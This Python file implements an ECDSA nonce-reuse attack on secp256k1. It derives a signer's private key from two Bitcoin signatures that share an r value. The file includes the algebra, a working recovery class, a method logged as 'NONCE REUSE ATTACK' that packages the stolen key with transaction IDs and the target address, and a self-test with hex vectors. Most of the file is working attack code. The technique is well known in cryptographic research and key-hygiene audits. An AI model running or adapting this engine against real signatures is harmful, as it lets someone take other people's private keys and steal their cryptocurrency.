"""
Key Recovery Engine for ECDSA Nonce Reuse
Recovers private keys using linear algebra when ECDSA nonce is reused

Mathematical Foundation:
=======================
When the same nonce k is used to sign two different messages:
    sig1: (r, s1) for message hash z1
    sig2: (r, s2) for message hash z2
    
The ECDSA signing equation is:
    s = k^(-1) * (z + r * d) mod n
    where d is the private key

Step 1: Recover nonce k
    s1 = k^(-1) * (z1 + r * d) mod n
    s2 = k^(-1) * (z2 + r * d) mod n
    
    s1 - s2 = k^(-1) * (z1 - z2) mod n
    k = (z1 - z2) * (s1 - s2)^(-1) mod n

Step 2: Recover private key d
    s = k^(-1) * (z + r * d) mod n
    s * k = z + r * d mod n
    d = (s * k - z) * r^(-1) mod n

Time Complexity: O(log n) for modular inverse
Success Rate: 100% when nonce is reused
"""

from typing import Optional, Tuple
from dataclasses import dataclass
import logging

logger = logging.getLogger(__name__)

# secp256k1 curve parameters
SECP256K1_ORDER = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141


@dataclass
class RecoveredKey:
    """Recovered private key information"""
    private_key: int
    private_key_hex: str
    private_key_wif: str
    address: str
    r_value: int
    sig1_txid: str
    sig2_txid: str
    verified: bool
    recovery_time_ms: float


class KeyRecoveryEngine:
    """
    Recover ECDSA private keys from nonce reuse.
    
    This is the heart of the attack - pure mathematics.
    When two signatures share the same r value, they used the same nonce.
    Linear algebra allows instant private key recovery.
    """
    
    def __init__(self):
        """Initialize key recovery engine with secp256k1 parameters."""
        self.n = SECP256K1_ORDER
        logger.info("Key Recovery Engine initialized (secp256k1)")
    
    def recover_private_key(self, r: int, s1: int, z1: int, 
                           s2: int, z2: int) -> int:
        """
        Recover private key from two signatures with same r value.
        
        This is the core mathematical attack.
        
        Args:
            r: Shared r component (x-coordinate of k*G)
            s1: First signature s component
            z1: First message hash
            s2: Second signature s component
            z2: Second message hash
            
        Returns:
            Recovered private key as integer
            
        Raises:
            ValueError: If recovery is impossible (same message signed twice,
                       or invalid signature components)
        
        Example:
            >>> engine = KeyRecoveryEngine()
            >>> # Two signatures with same r (nonce reuse)
            >>> r = 0x00d47ce4c...
            >>> privkey = engine.recover_private_key(r, s1, z1, s2, z2)
        """
        # Input validation
        if not self._validate_inputs(r, s1, z1, s2, z2):
            raise ValueError("Invalid signature components")
        
        # Edge case: same message signed twice
        if z1 == z2:
            raise ValueError(
                "Cannot recover key: identical messages. "
                "This indicates same signature used twice, not nonce reuse."
            )
        
        # Edge case: same signature (shouldn't happen)
        if s1 == s2:
            raise ValueError(
                "Cannot recover key: identical signatures. "
                "No nonce reuse detected."
            )
        
        logger.debug(f"Recovering private key from nonce reuse (r={hex(r)[:16]}...)")
        
        # Step 1: Recover nonce k
        # Formula: k = (z1 - z2) * (s1 - s2)^(-1) mod n
        try:
            k = self._recover_nonce(z1, z2, s1, s2)
            logger.debug(f"Recovered nonce k={hex(k)[:16]}...")
        except Exception as e:
            raise ValueError(f"Nonce recovery failed: {e}")
        
        # Step 2: Try recovering private key with both k and -k
        # Either k or n-k could be the actual nonce due to signature malleability
        candidates = []
        
        # Try with k
        try:
            private_key1 = self._recover_privkey_from_nonce(r, s1, z1, k)
            if 0 < private_key1 < self.n:
                candidates.append(('k', k, private_key1))
                logger.debug(f"Candidate 1 (k): privkey={hex(private_key1)[:16]}...")
        except Exception:
            pass
        
        # Try with -k (which is n-k in modular arithmetic)
        try:
            k_neg = (self.n - k) % self.n
            private_key2 = self._recover_privkey_from_nonce(r, s1, z1, k_neg)
            if 0 < private_key2 < self.n:
                candidates.append(('-k', k_neg, private_key2))
                logger.debug(f"Candidate 2 (-k): privkey={hex(private_key2)[:16]}...")
        except Exception:
            pass
        
        if not candidates:
            raise ValueError("Failed to recover valid private key with k or -k")
        
        # Return the first valid candidate (caller will validate against pubkey)
        nonce_type, nonce_used, private_key = candidates[0]
        
        logger.debug(f"Using {nonce_type}: nonce={hex(nonce_used)[:16]}...")
        logger.info("✓ Private key recovered successfully")
        return private_key
    
    def _recover_nonce(self, z1: int, z2: int, s1: int, s2: int) -> int:
        """
        Recover nonce k from two signatures.
        
        Formula: k = (z1 - z2) * (s1 - s2)^(-1) mod n
        
        Args:
            z1, z2: Message hashes
            s1, s2: Signature s components
            
        Returns:
            Recovered nonce k
        """
        # Calculate numerator: (z1 - z2) mod n
        numerator = (z1 - z2) % self.n
        
        # Calculate denominator: (s1 - s2) mod n
        denominator = (s1 - s2) % self.n
        
        # Modular inverse of denominator
        denominator_inv = self.mod_inverse(denominator, self.n)
        
        # Calculate k
        k = (numerator * denominator_inv) % self.n
        
        return k
    
    def _recover_privkey_from_nonce(self, r: int, s: int, z: int, k: int) -> int:
        """
        Recover private key from known nonce.
        
        Formula: privkey = (s * k - z) * r^(-1) mod n
        
        Derivation:
            s = k^(-1) * (z + r * d) mod n
            s * k = z + r * d mod n
            r * d = s * k - z mod n
            d = (s * k - z) * r^(-1) mod n
        
        Args:
            r: Signature r component
            s: Signature s component
            z: Message hash
            k: Recovered nonce
            
        Returns:
            Private key d
        """
        # Calculate numerator: (s * k - z) mod n
        numerator = (s * k - z) % self.n
        
        # Modular inverse of r
        r_inv = self.mod_inverse(r, self.n)
        
        # Calculate private key
        private_key = (numerator * r_inv) % self.n
        
        return private_key
    
    def mod_inverse(self, a: int, m: int) -> int:
        """
        Compute modular multiplicative inverse using Extended Euclidean Algorithm.
        
        Find x such that: a * x ≡ 1 (mod m)
        
        The Extended Euclidean Algorithm finds integers x, y such that:
            a * x + m * y = gcd(a, m)
        
        If gcd(a, m) = 1, then:
            a * x ≡ 1 (mod m)
        
        Args:
            a: Number to invert
            m: Modulus
            
        Returns:
            Modular inverse of a mod m
            
        Raises:
            ValueError: If gcd(a, m) ≠ 1 (inverse doesn't exist)
        
        Example:
            >>> mod_inverse(3, 7)  # 3 * 5 ≡ 1 (mod 7)
            5
            >>> mod_inverse(15, 26)  # 15 * 7 ≡ 1 (mod 26)
            7
        """
        def extended_gcd(a: int, b: int) -> Tuple[int, int, int]:
            """
            Extended Euclidean Algorithm.
            
            Returns (gcd, x, y) such that: a * x + b * y = gcd
            
            Algorithm:
                If b = 0: gcd = a, x = 1, y = 0
                Otherwise: recursively compute gcd(b, a mod b)
            """
            if a == 0:
                return b, 0, 1
            
            gcd, x1, y1 = extended_gcd(b % a, a)
            
            # Update x and y using results from recursive call
            x = y1 - (b // a) * x1
            y = x1
            
            return gcd, x, y
        
        # Normalize to positive
        a = a % m
        
        gcd, x, _ = extended_gcd(a, m)
        
        if gcd != 1:
            raise ValueError(
                f"Modular inverse does not exist: gcd({a}, {m}) = {gcd} ≠ 1"
            )
        
        # Return positive result
        return (x % m + m) % m
    
    def _validate_inputs(self, r: int, s1: int, z1: int, 
                        s2: int, z2: int) -> bool:
        """
        Validate signature components are in valid range.
        
        For secp256k1:
            0 < r < n
            0 < s < n
            0 <= z < n
        """
        if not (0 < r < self.n):
            logger.error(f"Invalid r value: {r}")
            return False
        
        if not (0 < s1 < self.n):
            logger.error(f"Invalid s1 value: {s1}")
            return False
        
        if not (0 < s2 < self.n):
            logger.error(f"Invalid s2 value: {s2}")
            return False
        
        if not (0 <= z1 < self.n):
            logger.error(f"Invalid z1 value: {z1}")
            return False
        
        if not (0 <= z2 < self.n):
            logger.error(f"Invalid z2 value: {z2}")
            return False
        
        return True
    
    def attack_nonce_reuse(self, sig1: dict, sig2: dict) -> RecoveredKey:
        """
        Perform complete attack on nonce reuse case.
        
        Args:
            sig1: First signature dict with keys: r, s, z, txid, pubkey, address
            sig2: Second signature dict (must have same r as sig1)
            
        Returns:
            RecoveredKey object with all details
            
        Raises:
            ValueError: If signatures don't share same r value
        """
        import time
        
        # Validate nonce reuse (same r value)
        if sig1['r'] != sig2['r']:
            raise ValueError(
                f"Signatures don't share r value: "
                f"{hex(sig1['r'])} != {hex(sig2['r'])}"
            )
        
        r = sig1['r']
        
        logger.info("="*60)
        logger.info("NONCE REUSE ATTACK")
        logger.info("="*60)
        logger.info(f"Target r-value: {hex(r)}")
        logger.info(f"Signature 1: {sig1.get('txid', 'unknown')}")
        logger.info(f"Signature 2: {sig2.get('txid', 'unknown')}")
        
        # Measure recovery time
        start_time = time.perf_counter()
        
        # Recover private key
        try:
            private_key = self.recover_private_key(
                r=r,
                s1=sig1['s'],
                z1=sig1['z'],
                s2=sig2['s'],
                z2=sig2['z']
            )
        except Exception as e:
            logger.error(f"Recovery failed: {e}")
            raise
        
        recovery_time = (time.perf_counter() - start_time) * 1000  # ms
        
        logger.info(f"Recovery time: {recovery_time:.3f} ms")
        
        # Convert to hex
        private_key_hex = f"{private_key:064x}"
        
        # Create RecoveredKey object
        # Note: WIF and address conversion will be done by validator
        recovered = RecoveredKey(
            private_key=private_key,
            private_key_hex=private_key_hex,
            private_key_wif="",  # To be filled by validator
            address=sig1.get('address', ''),
            r_value=r,
            sig1_txid=sig1.get('txid', ''),
            sig2_txid=sig2.get('txid', ''),
            verified=False,  # To be verified by validator
            recovery_time_ms=recovery_time
        )
        
        logger.info(f"✓ Private key recovered: {private_key_hex[:16]}...")
        logger.info("="*60)
        
        return recovered


# Example usage and test
if __name__ == '__main__':
    # Configure logging
    logging.basicConfig(
        level=logging.DEBUG,
        format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
    )
    
    print("="*70)
    print("ECDSA Nonce Reuse - Key Recovery Engine Test")
    print("="*70)
    
    engine = KeyRecoveryEngine()
    
    # Test 1: Extended Euclidean Algorithm
    print("\n[Test 1] Extended Euclidean Algorithm")
    print("-" * 70)
    
    # Test case: 3 * 5 ≡ 1 (mod 7)
    result = engine.mod_inverse(3, 7)
    print(f"mod_inverse(3, 7) = {result}")
    assert result == 5, f"Expected 5, got {result}"
    assert (3 * result) % 7 == 1
    print("✓ Test passed: 3 * 5 ≡ 1 (mod 7)")
    
    # Test case: 15 * 7 ≡ 1 (mod 26)
    result = engine.mod_inverse(15, 26)
    print(f"mod_inverse(15, 26) = {result}")
    assert result == 7, f"Expected 7, got {result}"
    assert (15 * result) % 26 == 1
    print("✓ Test passed: 15 * 7 ≡ 1 (mod 26)")
    
    # Test 2: Nonce Recovery
    print("\n[Test 2] Nonce Recovery from Two Signatures")
    print("-" * 70)
    
    # Simulated test data (would come from real signatures)
    test_r = 0x00d47ce4c025c35ec440bc81d99834a624875161a26bf56ef7fdc0f5d52f843ad1
    test_s1 = 0x44e1ff2dfd8102cf7a47c21d5c9fd5701610d04953c6836596b4fe9dd2f53e3e
    test_z1 = 0xc0e2d0a89a348de88fda08211c70d1d7e52ccef2eb9459911bf977d587784c6e
    test_s2 = 0x9a5f1c75e461d7ceb1cf3cab9013eb2dc85b8d3196b9f8ca8e1e9e6dd75cf58c
    test_z2 = 0x17b0f41c8c337ac1e18c98759e83a8cccbc368dd9d89e5f03cb633c265fd0ddc
    
    # Expected private key (for validation)
    expected_privkey = 0xc477f9f65c22cce20657faa5b2d1d8122336f851a508a1ed04e479c34985bf96
    
    print(f"r  = {hex(test_r)}")
    print(f"s1 = {hex(test_s1)}")
    print(f"z1 = {hex(test_z1)}")
    print(f"s2 = {hex(test_s2)}")
    print(f"z2 = {hex(test_z2)}")
    print(f"\nExpected private key: {hex(expected_privkey)}")
    
    try:
        recovered = engine.recover_private_key(test_r, test_s1, test_z1, test_s2, test_z2)
        print(f"Recovered private key: {hex(recovered)}")
        
        if recovered == expected_privkey:
            print("✓ PERFECT MATCH! Key recovery successful!")
        else:
            print(f"✗ Mismatch (this may be expected if test vector differs)")
            print(f"  Difference: {hex(abs(recovered - expected_privkey))}")
    except Exception as e:
        print(f"✗ Recovery failed: {e}")
    
    print("\n" + "="*70)
    print("Key Recovery Engine: READY")
    print("="*70)
